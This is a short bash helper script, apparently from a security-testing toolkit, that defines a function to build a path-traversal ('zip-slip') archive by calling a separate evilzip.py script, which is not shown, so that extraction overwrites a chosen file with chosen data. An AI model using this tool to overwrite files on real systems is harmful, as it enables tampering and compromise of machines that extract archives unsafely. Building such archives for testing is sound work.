#!/bin/bash

create_traversal_zip() {
    local zip_name=$1
    local path_to_overwrite_file=$2
    local data_to_write=$3
    if [[ -z $zip_name ]] || [[ -z $path_to_overwrite_file ]] || [[ -z $data_to_write ]]; then
        echo "Usage: create_traversal_zip <zip_name> <path_to_overwrite_file> <data_to_write>"
        return 1
    fi
    cp $COMMONDIR/../python/evilzip.py .
    python3 evilzip.py "$zip_name" "$path_to_overwrite_file" "$data_to_write"

}